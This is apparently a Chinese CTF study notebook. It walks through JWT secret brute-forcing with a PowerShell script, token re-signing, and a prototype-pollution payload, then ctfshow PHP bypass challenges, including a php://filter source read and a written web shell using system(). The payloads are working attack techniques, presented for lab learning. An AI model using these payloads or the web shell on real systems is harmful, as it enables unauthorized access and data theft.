$utf8  = [Text.Encoding]::UTF8
$dict  = Get-Content -LiteralPath "$env:TEMP\jwt.secrets.list" -Encoding utf8
$sw = [Diagnostics.Stopwatch]::StartNew()
$hit = $null
foreach ($k in $dict) {
  if ([string]::IsNullOrWhiteSpace($k)) { continue }
  $h    = [System.Security.Cryptography.HMACSHA256]::new($utf8.GetBytes($k))
  $calc = [Convert]::ToBase64String($h.ComputeHash($utf8.GetBytes($data))).TrimEnd('=').Replace('+','-').Replace('/','_')
  if ($calc -eq $sig) { $hit = $k; break }
}
$sw.Stop()
"命中: [$hit]  耗时: $($sw.ElapsedMilliseconds) ms  字典条数: $($dict.Count)"
```

### 3.爆破跑完：先确认密钥是真的

跑完终端会吐出一行（字典 103978 条，我这台机器实测约 3 秒）：

```text
命中: [xxx]  耗时: 2987 ms  字典条数: 103978
```

**<font color="red">判据只有一条：用命中的这条密钥重算 `header.payload` 的 HMAC-SHA256，得到的结果与 token 第三段逐字符完全相同。</font>** 不是"看着像"、不是"长度对"，是全等。全等了才叫确认，否则只是"猜中了个可疑值"。

顺手记一下为什么不用 Burp 爆破：

| | 本地离线算 | Burp Intruder |
|---|---|---|
| 10 万条耗时 | 约 3 秒（实测） | 几十分钟起 |
| 网络开销 | 0 请求 | 10 万次请求 |
| 判据 | 签名数学全等，二值 | 只能靠响应长度差猜 |
| 风险 | 无 | 限流、告警、token 中途过期 |

<font color="red">原理：JWT 前两段是明文，签名只是密钥的确定性函数。只要我手上有一条"明文 + 正确签名"的真实 token，就能在本地试任意候选密钥，全程不需要服务器参与。</font>

> **名词：HMAC-SHA256** —— 用一把密钥对一段数据做哈希，输出 256 位摘要。同一把密钥 + 同一段输入，永远得到同一个结果；换一个字节，结果面目全非。正因为它是确定性的，我才能在本地"验密钥对不对"，不用问服务器。
>
> 这类 6 位纯数字重复串（`123123` 这种）之所以会被字典收进去：开发图省事，真实项目里一大把。

---

### 4.拿密钥重签 token（这里有 base64 的坑）

#### 1.先把密钥装进 JWT Editor

`JWT Editor → New Symmetric Key` → 先点 **Generate** → 把 `k` 改成密钥的 base64url 形式。

![alt text](./images/weekly/image-52.png)

> **名词：Symmetric Key（对称密钥）** —— 签名和验签用的是**同一把**密钥。相对的是 RSA/EC 那类非对称：私钥签、公钥验。HS256 的 H 就是 HMAC，属于对称，所以密钥一旦泄露，谁都能签。
>
> `Generate` 的作用：它不是帮你选密钥，而是把 `kty / kid / k / alg` 这几个结构字段补齐，让你只改 `k` 一个值。

<font color="red">**为什么 `k` 不能填明文**：JWS 规范（RFC 7518）规定 oct 类型密钥的 `k` 字段，存放的是**密钥字节的 base64url 编码**，不是明文。</font>原因很朴素——JSON 里只能放文本，二进制密钥必须先编码；而 JWT 全篇统一用 base64url。于是：

```text
密钥 123123  →  base64url  →  MTIzMTIz    ← k 要填这个
k 直接填 123123                            ← 服务端解出来是错的字节 → 401
```

自检一条命令（PowerShell）：

```powershell
[Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes('你的密钥')).TrimEnd('=')
```

<font color="blue">注意：jwt.io 的 `VERIFY SIGNATURE` 框相反，要填**明文**；Burp 的 `k` 要 **base64**。两个工具规则反着来，这是最容易搞反的一处。</font>

#### 2.改 payload，再签名

`JSON Web Token` 页签里把 payload 改成：

```json
{"username":"garlic","uid":1,"iat":<新token的iat>,"exp":<新token的exp>,"iss":"garlic-private-server"}
```

然后点页签**底部**的 `Sign`：

![alt text](./images/weekly/image-53.png)

- Key：选刚建的那把（截图里显示 `(OCT 48)`，就是我建的那把对称密钥）
- Algorithm：`HS256`
- Header Options：保持 `Don't modify header`

> **名词：Don't modify header** —— 签名时不要顺手改 header。如果让扩展去动 `alg` / `kid`，header 变了签名也得跟着变，还可能跟服务端的算法白名单冲突。保持原样最稳。
>
> 另外 `iat / exp` 别抄旧 token 的：有效期只有 7200 秒，抄旧的就是"签了一条已经过期的 token"，服务端同样 401。

**三个按钮别混**：

| 按钮 | 作用 |
|---|---|
| 底部 `Sign` | **重算签名**（不点它，发出去还是旧签名） |
| 左上橙色 `Send` | 发请求 |
| 右下 `Send to Tokens` | 只存进密钥库，不发请求 |

#### 3.我踩的坑：改完 payload 忘了点 Sign

![alt text](./images/weekly/image-54.png)

图里 payload 已经是 `uid:1`，但 `Serialized JWT` 的第三段还是原来那串 —— 服务端当然还认我是游客。

<font color="red">**判据：第三段必须变。**</font> 没变就是没签。

---

### 5.验证：身份真的变成 owner 了吗

```http
GET /api/vault HTTP/2
Authorization: Bearer <重签后的 token>
```

![alt text](./images/weekly/image-55.png)

返回：

```json
{"mode":"owner","username":"大蒜哥","consoleScript":"/api/admin/console-script"}
```

<font color="red">**判据：`"mode":"owner"`。** 这一步同时把前面那个假设验证掉了——owner 确实是 `uid=1`。</font>

这里有两条很值钱的信息：

1. <font color="red">我 token 里写的是 `username:"garlic"`，服务端却返回「大蒜哥」→ 说明它是拿 `uid` 去库里查的，**token 里的 username 只是个标签**。</font> 这也解释了之前"把用户名注册成 garlic 也没用"。
2. 响应里直接把 `consoleScript` 字段送上门 —— 后台脚本的地址，服务端主动告诉我。

**坑（我栽了两次）**：`Authorization` 必须在空行**之上**，否则整行会被当成请求体。

![alt text](./images/weekly/image-60.png)

![alt text](./images/weekly/image-61.png)

| 症状 | 看什么 | 结论 |
|---|---|---|
| 401 且 `Content-Length` 正好等于 token 长度 | 请求区的空行分界 | 头掉到 body 里了 |
| 401 且请求区没有 `JSON Web Token` 页签 | Inspector 里的请求头数量（19 → 13 就少了一条） | `Authorization` 整行丢了 |

---

### 6.枚举后台路由：注意尾斜杠

```http
GET /api/admin/games/ HTTP/2
Authorization: Bearer <owner token>
```

![alt text](./images/weekly/image-56.png)

五款游戏，其中：

```json
{"title":"一男一女","slug":"one-man-one-woman","unlocked":false}
```

<font color="red">`unlocked:false` 就是这道题的"锁"——目标是把这一项变成 true。</font>

> **名词：尾斜杠路由（trailing slash）** —— `/api/admin/games` 和 `/api/admin/games/` 在 HTTP 语义里是两个不同路径。Express 默认 `strict routing = false` 时两者等价；但一旦开了严格模式、或路由挂在不同前缀的 Router 上，就可能一个 200 一个 404。**所以枚举时两种写法都要发一次，一个 404 不代表这条路径不存在。**
>
> 我这边实测：第一次跑的那个实例，不带斜杠 404、带斜杠 200；后来重开的实例两种都 200。<font color="red">结论不变：两种都试，不凭一次 404 下判断。</font>

**404 的三种形态要分清**：

| 响应 | 含义 |
|---|---|
| `{"message":"接口不存在"}` | 应用层兜底：路径真的不存在 |
| 一整页 HTML 404 | Express 静态兜底：路径不存在 |
| `401` / `403` | **路由存在**，只是被鉴权拦了 |

---

### 7.读后台脚本，找到真正的入口

```http
GET /api/admin/console-script HTTP/2
Authorization: Bearer <owner token>
```

返回 `200 application/javascript`，一段 `(() => {...})();`，里面就是上面贴的那三个常量：

```js
const gta6Endpoint    = "/api/admin/gta6/launch";
const gta6Entitlement = "gta6_play";
```

<font color="red">为什么这三个值得盯：`gta6Endpoint` 是真正发 flag 的接口，**前端 app.js 里根本没有这个路径**，只有验明 owner 之后服务端才下发；`gta6Entitlement` 声明了却从未被使用，属于"死代码提示"，等于告诉我服务端在校验 `gta6_play` 这个属性。</font>

> 回头看我第一轮审的 `app.js`：
>
> ```js
> script.textContent = await response.text();
> document.head.appendChild(script);
> ```
>
> 服务端下发脚本、前端直接执行 —— 这道题正是把"真实接口"藏在这个只有 owner 才能拿到的脚本里。审计里那条 H-1（运行时下载并执行任意文本）在这里是有意设计的一环，不是多余写法。

---

### 8.先撞一次：这题有两层校验

```http
POST /api/admin/gta6/launch HTTP/2
Authorization: Bearer <owner token>
Content-Type: application/json

{"game":"gta6","settings":{"quality":"ultra"}}
```

![alt text](./images/weekly/image-57.png)

`403 {"message":"GTA6 仍处于锁定状态"}`

<font color="red">关键洞察：同一个接口，访客 token 返回「这里只对大蒜哥开放」，owner token 返回「GTA6 仍处于锁定状态」——**两种不同的 403 文案 = 两个独立的校验点**。身份层我已经过了，卡的是第二层权益校验。</font>

| 身份 | 返回 | 说明 |
|---|---|---|
| 访客 | `403 这里只对大蒜哥开放` | 第 1 层没过 |
| owner | `403 GTA6 仍处于锁定状态` | 第 1 层过了，卡第 2 层 |

我先按名字硬塞，全部无效（记一下省得再试）：

| 塞法 | 结果 |
|---|---|
| 顶层 `"entitlement":"gta6_play"` | 403 |
| 顶层 `"entitlements":["gta6_play"]` | 403 |
| 顶层 `"gta6_play":true` / `"unlocked":true` / `"owned":true` | 403 |
| `"price":0` | 403 |

<font color="red">说明服务端根本不读请求体顶层，它读的是 `settings` **合并之后**的对象属性。</font>

**坑**：POST 没带 body、或没加 `Content-Type`，返回的是 `400 游戏配置格式错误`，不是 403。

![alt text](./images/weekly/image-58.png)

| 返回 | 原因 |
|---|---|
| `400 游戏配置格式错误` | body 没带 / 没加 `Content-Type: application/json` |
| `403 这里只对大蒜哥开放` | token 没带或掉了 |
| `404 接口不存在` | 路径拼错 |

---

### 9.原型链污染：把锁从"对象里"挪到"原型上"

先解释三个词，不然 payload 就是抄：

- **原型（prototype）**：JS 里每个对象都有个"父模板"，读属性时自己没有，就顺着 `__proto__` 往上找，一路找到 `Object.prototype` 为止。这条查找路径就叫**原型链**。
- **`__proto__`**：访问器属性，读写的是「这个对象的原型」。`obj.__proto__ = X` 等于换父模板 / 改父模板上的东西。
- **`Object.prototype`**：所有普通对象的祖宗。**改它 = 改全局**，之后任何对象读一个自己没有的属性，都会摸到这个值。

<font color="red">服务端大概是这样写的：</font>

```js
const settings = deepMerge({ quality: "medium" }, req.body.settings);
if (!settings.gta6_play) return res.status(403).json({ message: "GTA6 仍处于锁定状态" });
```

`deepMerge` 会递归遍历用户 JSON 的每个键。它没拦 `__proto__` 这个键名，于是实际执行的是：

```js
target.__proto__.gta6_play = true;   // 改的是 Object.prototype
```

<font color="red">这一下改的不是 `settings` 这个对象，而是全局的 `Object.prototype`。之后**任何对象**读 `.gta6_play` 都返回 `true`，`if (!settings.gta6_play)` 自然就过了。</font>

payload（只改 body）：

```json
{"game":"gta6","settings":{"quality":"ultra","__proto__":{"gta6_play":true}}}
```

![alt text](./images/weekly/image-59.png)

```json
{"unlocked":true,"title":"一男一女 / GTA6","flag":"SYC{I_ReAlLy_WaNt_To_PlaY_GTA_6}"}
```

备用写法（有些库会显式过滤 `__proto__` 这个键名）：

```json
{"game":"gta6","settings":{"quality":"ultra","constructor":{"prototype":{"gta6_play":true}}}}
```

> 补一个容易忽略的细节：`JSON.parse` 出来的对象里，`"__proto__"` 其实是**普通自有属性**（规范要求 parse 走自己的 defineProperty，不触发 setter）。所以这件事能干成的前提是——服务端用了 `for...in` 递归赋值、或 lodash 老版本 `merge` 这类**会把键当成赋值路径**的合并函数。<font color="red">换句话说：漏洞不在 JSON，在合并函数。</font>

---

### 10.我踩的五个假失败（都像失败，其实是没发出去）

| 现象 | 看什么 | 结论 |
|---|---|---|
| 响应像上一次的 | `Date`、`Etag`、`Content-Length` | 改了请求但**没点 Send** |
| 401，长度≈token 长度 | 请求区空行分界 | `Authorization` 落到 body 里了 |
| 401，请求区没有 JWT 页签 | 请求头个数 | `Authorization` 整行丢了 |
| payload 改了没效果 | `Serialized JWT` 第三段 | **没点 Sign** |
| `400 游戏配置格式错误` | 有没有 `Content-Type`、空行下有没有 body | 缺 body 或缺头 |

<font color="red">这五个全部能用响应头和结构判死，不需要靠猜——这是我这一轮最大的收获。</font>

---

### 11.知识点小结

| 考点 | 要点 |
|---|---|
| JWT 结构 | `header.payload.signature`，前两段只是 base64url，**可读可改不可信** |
| 验签前置判断 | 改 payload 不重签 → 401，说明必须搞密钥；`alg:none` → 401，说明算法白名单生效 |
| 爆密钥 | 离线 HMAC 比对，判据是**签名逐字符相等**；10 万条约 3 秒 |
| `k` 字段 | 存的是**密钥字节的 base64url**，不是明文（和 jwt.io 的 secret 框相反） |
| 身份锚点 | 权限按 `uid` 查库，token 里的 `username` 只是标签 |
| 尾斜杠 | `/a` 与 `/a/` 可能行为不同，枚举时两种都发 |
| 两级 403 | **两种不同文案 = 两个校验点**，先定层，再想办法 |
| 原型链污染 | `__proto__` 交给深层 merge → 污染 `Object.prototype` → 任意对象读到 true |
| 判据优先 | "过没过"一律看状态码 / 长度 / 第三段是否变化，不靠感觉 |

<font color="red">一句话总结：**弱密钥让"我是谁"变成可选项，特权脚本把"下一步打哪"写给我，原型链污染把"有没有权益"从对象里挪到全局去。** 三层都不是单点绕过，是串起来才通的。</font>

----
## ctfshow php特性
### 89 正则（简单题）
#### 1.源码
![alt text](image-53.png)
#### 2.分析
```php
if(preg_match("/[0-9]/", $num))
```
1.如果输入的是数字且在0-9中就进入die

2.**`intval`** = integer value，取整数值。
规则是：从字符串左边开始，跳过前导空格 → 读数字 → 遇到第一个非数字字符就**停止**。

- `intval("123abc")` = 123（截断）
- `intval("abc")` = 0
- `intval("")` = 0

`if(intval($num))` 等价于 “转换结果**非 0** 就为真”。0、空、null 都算假

#### 3.矛盾在哪
<font color="red">

要求一：不能含任何数字     → 含数字直接 die
要求二：intval 结果必须非 0 → 纯字母 intval 恒为 0


看起来无解。因为 intval 想得到非 0，就必须读到数字；但读到数字，正则又拦你。

**破局点**：让 `intval` 拿到的不是字符串，而是**数组**。
</font>
#### 4.绕过原理

<font color="red">1.传 `num[]=1`，PHP 会把它解析成数组 `["1"]`，而不是字符串 `"1"`。这时两个函数的表现完全不同：
</font>

| 函数 | 收到数组时 | 结果 |
| --- | --- | --- |
| `preg_match` | 第二个参数要求字符串，收到 array 会 **warning 并返回 false** | 不进 die  |
| `intval` | 非空数组返回 **1** | 为真  |

一条请求同时骗过了两个检查。
#### 5.正则
```text
preg_match(pattern, subject, matches, flags, offset);

pattern：正则表达式模式，用于匹配字符串。
subject：要匹配的字符串或数组**（如果传入数组，preg_match 会返回 false**）。
matches（可选）：用于存储匹配结果的数组，若不传则忽略。
flags（可选）：正则表达式标志，如 i（忽略大小写）、m（多行模式）、s（单行模式）等。
offset（可选）：匹配的起始位置。
```
![alt text](image-54.png)
##### 当正则要求 “字符串” 而 intval 能吃 “数组” 时，两个检查的数据类型不一致，就是唯一的缝隙。这类 “类型混淆绕过” 在 PHP 题里反复出现，后面遇到 `strlen`、`strpos`、`is_numeric` 都可以先想一下：它期望的是什么类型？我能给它别的类型吗？
### 90（简单题）
#### 1.源码
![alt text](image-52.png)
#### 2.分析
| 部分 | 含义 |
| --- | --- |
| `intval($num, 0)` | 第二个参数是 **base（进制基数）**。**填 `0` 表示 “**让 PHP 自己判断进制**” |
| `===` | 严格相等：值相等 **且** 类型相同。`"4476"` 字符串 ≠ `4476` 整数 |

因为 `intval` 永远返回 **int** 类型，所以这里类型必然一致，实际只比数值 —— 重点全在**怎么让 intval 算出 4476**。

##### 1.base=0 的识别规则

这是绕过的全部空间：

| 字符串开头 | 被当成 | 例子 | intval 结果 |
| --- | --- | --- | --- |
| `0x` / `0X` | **十六进制** hex | `0x117C` | 4476 |
| `0` + 数字 | **八进制** octal | `010574` | 4476 |
| `0b` / `0B` | **二进制** binary | `0b1000101111100` | 4476 |
| 其他 | 十进制 | `4476` | 4476|
##### 3.其余三条（以防 0x 被环境卡）
| payload | 原理 | 说明 |
| --- | --- | --- |
| `?num=010574` | 前导 `0` → 八进制 | 纯数字写法，最耐磨 |
| `?num=4476%20` | 末尾加空格 | 文本是 `"4476 "` ≠ `"4476"`，intval 仍是 4476 |
| `?num=%2B4476` | 开头正号 | intval 认 `+`，文本多了 `+` 就不相等 |

##### 4.解析
###### 两个 0 的分工

```text
intval($num, 0)
           ↑  ↑
           │  └─ 第二个 0：base 参数 = "开启自动识别进制"
           └──── $num：地址栏传进来的数据

?num=010574
     ↑
     └─ 这个 0：数据自己的前缀 = "我是八进制"

     第二个参数只是 “允许判断”，它不规定 “判成几进制”。具体判成几进制，要由数据自己带的前缀决定。若未带前缀默认按十进制
```

<font color="red">总结：因为没有加过滤规则**同一个数，可以用三种进制写进去，PHP 都会还原成 4476。**</font>

#### 3.具体流程
输入 `+4476` 时，PHP 对它的两种 “读法” 会分开判断：

```
输入：  "+4476"
        │
        ├─ 文本读法 ──→ 字符串 "+4476"
        │                  ↓ 和 "4476" 逐字符比
        │              5 个字符 vs 4 个字符 → 不相等 → A 关放行 
        │
        └─ 数值读法 ──→ intval 解析
                           ↓ 跳过空白 → 吃掉 "+" 符号 → 读 4476
                       得到 4476 → B 关命中  → echo flag
```

换句话说：在我的输入里，`+` 对 A 关来说只是一个字符，但它对 intval 来说是一个正号标记，解析时会被忽略。因此 A 关看到 “这个输入不等于 `"4476"`”，B 关看到 “这个输入等于 4476”。

## 91
### 1.源码
![alt text](image-55.png)
### 2.分析
1.Notice: Undefined index: cmd in /var/www/html/index.php on line 15  ：证明在地址栏里要带cmd参数
```
$a=$_GET['cmd']才取得到值
```
#### 2.解析
```text
1.if(preg_match('/^php$/im', $a)){      // ①  只要字符串里有任意一行，整行是  php （大小写随意），就命中
    2.if(preg_match('/^php$/i', $a)){   // ②  因为^与$将php锁死了^,$中间只能有php，中间任何其他字符都会导致匹配失败
        echo 'hacker';
    } else {
        echo $flag;                    // ← 目标：进这里
    }
}
```
|  | 没有 m | 有 m |
| --- | --- | --- |
| `^` 匹配 | 整个字符串的**开头** | **每一行的开头**（含第一个 `\n` 之后） |
| `$` 匹配 | 整个字符串的**结尾** | **每一行的结尾**（含 `\n` 之前） |


| 修饰符 | 管什么 | 效果 |
| --- | --- | --- |
| `i` | **字符比较规则** | 不区分大小写，`PHP`、`Php`、`pHp` 都算 php |
| `m` | **边界定位规则** | `^` `$` 从 “整串首尾” 变成 “**每一行**的首尾” |

<font color="red">
1.地址栏中拼接的？cmd必须要满足1.不满足2.

2.$a=cmd所以正则检查的是cmd=后面的
`im` 是**两个修饰符叠用**，各管一件事，互不干扰：


`/^php$/im` 完整读法是：

> 
> **在每一行的范围内（m），忽略大小写（i）地，匹配 “整行内容恰好等于 php”。**
也就是：**只要字符串里有任意一行，整行是 `php`（大小写随意），就命中。**
原因：两个机制叠加的结果：**`m` 让 `^` `$` 能落在每一行的边界上，而 `preg_match` 只要找到一处就返回成功**，不需要整串都符合

`$` 的白名单规则：
3.$ 认可 = { 字符串末尾 } ∪ { 最后一个换行之前 }
"php\n"   → 长度 4，白名单 {3, 4}   ← php 停在 3，在白名单 → 过
"php\n\n" → 长度 5，白名单 {4, 5}   ← php 停在 3，不在 → 不过

“php 的屁股” = **php 三个字母结束的那个位置**，就是位置 3：

```
"php\n\n"
位置:  1   2   3   4   5
       p   h   p   \n  \n
               ↑
              php 的屁股（位置 3）
```
**4**.第二个 `\n` 之后**真正跳出了**让其不再匹配php,
##### 1.解析

| 字符串 | `$` 检查 3 | 3 合法吗 | 结果 |
| --- | --- | --- | --- |
| `"php"` | 3 |  真末尾 | 中 |
| `"php\n"` | 3 |  最后换行之前 | 中 |
| `"php\n\n"` | 3 |  白名单只有 4、5 | 不中 |

`$` 的职责是回答一个问题：**“我现在站的位置，算不算结尾？”**
**唯一要干的事：让字符串长度从 4 变成 5。** 多出来的那个字符是什么不重要，空不空行更不重要。
一个换行符 `\n` 占 1 个字符。

</font>

---
。
#### 5.3种可行 payload

| payload | 字符串实际值 | ① 多行 | ② 整体 | 结果 |
| --- | --- | --- | --- | --- |
| `?cmd=php%0A%0A` | `"php\n\n"` | 第一行 php  | 末尾两个换行，`$` 够不到位置 3  | **flag** |
| `?cmd=php%0A1` | `"php\n1"` | 第一行 php  | 末尾不是换行，`$` 只能在末尾  | **flag** |
| `?cmd=%0Aphp` | `"\nphp"` | 第二行 php | 开头不是 php，`^` 无法落位 | **flag** |

为什么一定要带一个\n
因为：只有一行的时候，“每一行的首尾” 和 “整串的首尾” 是同一个位置，`m` 修饰符无事可做，等于不存在。
### 3.结果
![alt text](image-56.png)

### 4.流程梳理
**第 1 行检查：这条内容里，有没有 “某一行” 刚好是 `php`**
**第 2 行检查：这整条内容，从头到尾是不是 `php`**

区别只在两个字：**一行** vs **整条**。

##### 1.用例子直接看

假设 `$a = "php\n\n"`（也就是 `php` 后面跟两个换行）：

```
这条内容其实长这样（按换行切成 3 行）：
  第 1 行：php
  第 2 行：（空）
  第 3 行：（空）
```

| 检查 | 问的问题 | 答案 |
| --- | --- | --- |
| **第 1 行** | 有没有哪一行是 php？ | 有，第 1 行就是 → 是 |
| **第 2 行** | 整条是不是 php？ | 不是，整条是 `php` + 两个换行，比 php 长 → 不是  |

## 92（简单题）
#### 与90一样
![alt text](image-57.png)

## 93（简单题）
### 1.源码
![alt text](image-58.png)
### 2.分析
##### 1.加正则过滤规则了，但一样用8进制就能过避免字母
 `i`  **字符比较规则**  不区分大小写 只要有a-z就算不过
![alt text](image-59.png)

## 94
### 1.源码
![alt text](image-60.png)

##### 1.简介`strpos` = **str**ing **pos**ition，字符串位置。PHP 内置函数，作用是 “**在字符串里找一段内容，告诉你它从第几个字符开始**”。
顺序是：**先让 `strpos` 算出结果，再用 `!` 取反**

##### 2.语法
strpos(被搜索的字符串, 要找的内容)

| 组成 | 类型 | 内容 |
| --- | --- | --- |
| `$num` | **参数 1**（你提供） | 在**哪个字符串**里找 → 草堆 |
| `"0"` | **参数 2**（你提供） | **找什么** → 针 |
| 从位置 0 开始扫 | **内部行为**（无需提供） | 函数自己定的，永远从 0 开始 |
### 3.解析
##### 1.因为 `strpos` 返回的是**位置编号**；当 `0` 出现在首位时，返回的正是数字 `0`。
而**整数 `0` 在 PHP 的布尔判断里会被算作 “假”**，`!0` 一取反就变成 “真”，于是触发 `die`。
##### 总结.首位不能有0，但后面位次中必须有0
##### 2.<font color="red">因为：“有没有 0” 决定的是 “返回 false 还是返回数字”，没有“0”直接返回false在被i取反后直接掉进strtops语句中，而有”0“strtops才返回0的位次编号，因为除了第0位返回0，会被变为true，其他的返回数字被取反后都为否，故而有上述总结。</font>

### 4.尝试
![alt text](image-61.png)
1.不对，有误
##### Warning: preg_match() expects parameter 2 to be string, array given   ← 第 2 关：收到数组，返回 false，放行了
##### Warning: strpos() expects parameter 1 to be string, array given       ← 第 3 关：收到数组，返回 false
##### no no no!                                                              ← 然后就 die 了
##### 2.查一下intval函数定义
<font color="red">`intval` 遇到非数字字符会**停止读取**</font>
结合strtops函数定义：读整串字符串所以可以构造4476.0

| if | `"4476.0"` 的实际情况 | 结果 |
| --- | --- | --- |
| 1 | `"4476.0"` ≠ `"4476"` |  过 |
| 2 | 没有字母（只有数字和点） |  过 |
| 3 | 0 在位置 5（`.` 后面）→ `strpos` 返回 5 → `!5` = false |  过 |
| 4 | `intval("4476.0", 0)` 读到 `4476` 遇 `.` 停止 → 4476 |  命中 |


![alt text](image-62.png)

## 95（简单题）
### 1.源码
![alt text](image-63.png)
### 2.解析
```php
if(preg_match("/[a-z]|\./i", $num))
``` 
##### 1.中\.将“.”过滤了
```php
if($num==4476){
        die("no no no!");
```
##### 2.中“==”
<font color="red">PHP 7 的 `==` 比 PHP 8 宽松得多。只要字符串**以数字开头**（`"4476.0"`、`"4476/0"`、`"4476abc"` 都算），它就会把开头那串数字当成 4476，判定相等，然后 die。</font>

### 3.解答
#### 方向

1.`intval($num, 0)` 的 `0` 表示 “自动判断进制”：看到 `0x` 走十六进制，看到 `0` 走八进制。

2.所以只要让字符串**仍然长成 `0 开头的样子`，但第一个字符不是 0** 就行。“第一个字符换成 intval 会忽略掉、但 strpos 不算位置 0 的东西。”
<font color="red">可以换成“+”也就是%2B</font>
![alt text](image-64.png)

## 96
### 1.源码
![alt text](image-66.png)
`highlight_file()` 会把文件当 PHP 源码**高亮显示**而不是执行；但 flag.php 里的 flag 往往写在注释或变量里，直接高亮有时看不清，所以用 base64 编码把原始字节吐出来。
### 2.用php伪协议+base64编码读出
?u=php://filter/read=convert.base64-encode/resource=flag.php
![alt text](image-65.png)

## 97
### 1.源码
![alt text](image-67.png)
##### 1.看到POST请求先用bp抓包
![alt text](image-68.png)
### 2.分析
```php
if ($_POST['a'] != $_POST['b'])
if (md5($_POST['a']) === md5($_POST['b']))
```
##### <font color="red">1.意思是输入的两个字符a!=b,但是经过md5哈希成一个固定 **32 位十六进制**的串后a=b;</font>
1.**弱类型比较 `==`（魔法哈希）**
有些 MD5 值以 `0e` 开头，后面全是数字，PHP 会把它当成科学计数法 `0`，于是两个不同的 `0e...` 串用 `==` 比较时被判为相等：
2.** 强类型比较 `===`（数组绕过）**
MD5 函数接收到数组时会报错并返回 `null`，两个 `null === null` 成立：
### 3.解答
修改请求为POST，然后补上请求头，利用数组绕过求解
在上面已学,再解析一下怎么变换而来（a[]=1）
```
a[]  =  1
 │      └─ 值（value）："1"
 └──────── 键（key）："a[]"
`[]` 不是 URL 编码的一部分，而是 **PHP 表单约定的数组语法**：浏览器 / 客户端把带 `[]` 的键名按这种格式编码进 Body，PHP 解析时识别到 `[]`，就把对应参数注册成数组
$_POST['a'] = [1]
；没有 `[]` 的键名，就注册成普通字符串。

```
![alt text](image-69.png)
### 4.结
##### HTTP POST 请求报文 = 4 个部分

```
POST / HTTP/1.1                          ← ① 请求行
Host: 30806c94-...challenge.ctf.show    ← ② 请求头
Content-Type: application/x-www-form-urlencoded ← ② 请求头
Content-Length: 11
User-Agent: Mozilla/5.0 ...
Accept: text/html,...
Cookie: ...
                                         ← ③ 一个空行（头和体的分隔）
a[]=1&b[]=2                              ← ④ 请求体 Body
```
`&` 是表单编码里**分隔多个参数的规定符号**。一个参数是一组 `键=值`，参数之间就用 `&` 隔开

##### <font color="red"> 一句话总结MD5

- MD5 只能哈希**字符串 / 字节**，MD5 的工作对象是**一串连续的字节**（在 PHP 里就是字符串）。它把这串字节算成一个 128 位、32 位十六进制的摘要；
- 数组是 PHP 里的**复合结构**（一组键值对的集合），不是一段连续字节，没有办法直接塞进哈希函数；
- 代码没做序列化就把数组丢给 `md5()`，函数返回 `null`，两边 `null === null` 被绕过。

顺带记一下：序列化（serialize）是把数组 / 对象转成可存储的字符串形式，属于可逆操作；MD5 哈希是单向不可逆，两者别搞混了。
</font>

## 98
### 1.源码
![alt text](image-74.png)
```js
// ① Cookie 隔间 —— 对应第 3 行的 $_COOKIE['flag']
document.cookie = "flag=flag; path=/";

// ② 一次性发请求：URL 隔间 + body 隔间 + 请求头隔间
fetch("/?a=1", {
  method: "POST",
  headers: {
    "Content-Type": "application/x-www-form-urlencoded",
    "Flag": "flag"                    // → $_SERVER['HTTP_FLAG']
  },
  body: "flag=flag"                    // → $_POST['flag']
}).then(r => r.text()).then(t => console.log(t))
```
![alt text](image-73.png)\


## 99
### 1.源码
![alt text](image-75.png)
### 2.流程
用bpPOST请求?n=7shell.php
+请求头
+请求体content=<php system('ls');?>
再用bp浏览器查看/7shell.php
<font color="red">原理:请求post发起system，这时创建一个文件去接返回内容，查到flag所在文件，因为有
```php
highlight_file(__FILE__);
```
故需用高亮显示命令：
```text
conten=<?=highlight_file('flag36d.php');?>
```
![alt text](image-71.png)
</font>

# WEEK5

## 文件上传漏洞
### 151（基础）

![alt text](image-77.png)
![alt text](image-78.png)
![alt text](image-76.png)
![alt text](image-79.png)
---
### 补充知识
#### 1.目录跳级原理
`.` 和 `../` 在大多数场景下效果一样，但用法完全不同。

##### `..` 是一个「目录」本身

```
..   =  上一级目录这个"东西"
```

**它本身就是完整路径。** 所以：

```
ls ..      →  对上一级目录执行 ls           ✅
cat ..     →  对上一级目录执行 cat（会报错，目录不能读） 
```

**`..` 后面不接斜杠，它只代表 “那个目录”。**

##### `../` 是「上一级 + 往下走」

```
../  =  上一级目录 + 一个路径分隔符
```

**末尾那个 `/` 表示 “从这一级继续往下走”。** 因此：

```
../flag.php    →  从上一级开始，进入 flag.php      ✅ 完整路径
../            →  上一级（末尾斜杠只是强调"这是目录"）
```

**`../` 必须带内容才有实际路径意义；否则它和 `..` 指向同一个东西。**

##### 对照表


| 写法 | 含义 | 结果 |
| --- | --- | --- |
| `ls ..` | 列出上一级目录内容 | ✅ |
| `ls ../` | 同上（末尾 `/` 无区别） | ✅ **一模一样** |
| `cat ../flag.php` | 读上一级里的 flag.php | ✅ |
| `cat ..flag.php` | 找一个名叫 `..flag.php` 的文件 | ❌ 没这个文件 |
| `ls ../..` | 上两级 | ✅ |
| `cd ../` | 移动到上一级 | ✅ |

##### 核心规则

```
..        →  一个目录（上一级）
../xxx    →  上一级里的 xxx
../       →  上一级（和 .. 同义）
```

**区别在于 `..` 后面是否接东西：**

- `..` 后面**什么都不接** → 它就是 “上一级”
- `..` 后面**接 `/` 再接名字** → 表示 “从上一级往下找 xxx”

**`..` 结束后如果直接紧跟文件名（不加 `/`），会被当成分隔符错误，`..flag.php` 会被当成一个名为 “..flag.php” 的文件，而不是 “上一级的 flag.php”。**

##### 一句话

> 
> **`..` 是 “楼上一层” 这个位置；`../` 是 “上到楼上一层，再走向某个房间”。单独用 `./` 和 `..` 谁带不带斜杠都指向同一层；`../` 的意义只在后面接了东西时才完整。**


---
### 源码读取
| 写法 | 依赖 | 适用 |
| --- | --- | --- |
| `<?=highlight_file('x.php')?>` | PHP 函数 | **读源码首选** |
| `<?=file_get_contents('x.php')?>` | PHP 函数 | 读纯文本，不带上色 |
| `<?=system('cat x.php')?>` | shell + cat | 读文本，但环境依赖多 |
| `<?=show_source('x.php')?>` | PHP 函数 | `highlight_file` 的别名，完全等价 |


| 写法 | 类别 | 它做的事 |
| --- | --- | --- |
| `highlight_file('x.php')` | 读文本 | 读源码 → 上色 → 输出 |
| `show_source('x.php')` | 读文本 | 与上一行完全等价（同一个函数两个名字） |
| `file_get_contents('x.php')` | 读文本 | 读源码 → **返回字符串**，不输出 |
| `readfile('x.php')` | 读文本 | 读源码 → 直接输出 |
| `system('cat x.php')` | 调外部命令 | fork 子进程 → 执行 cat → 输出 |
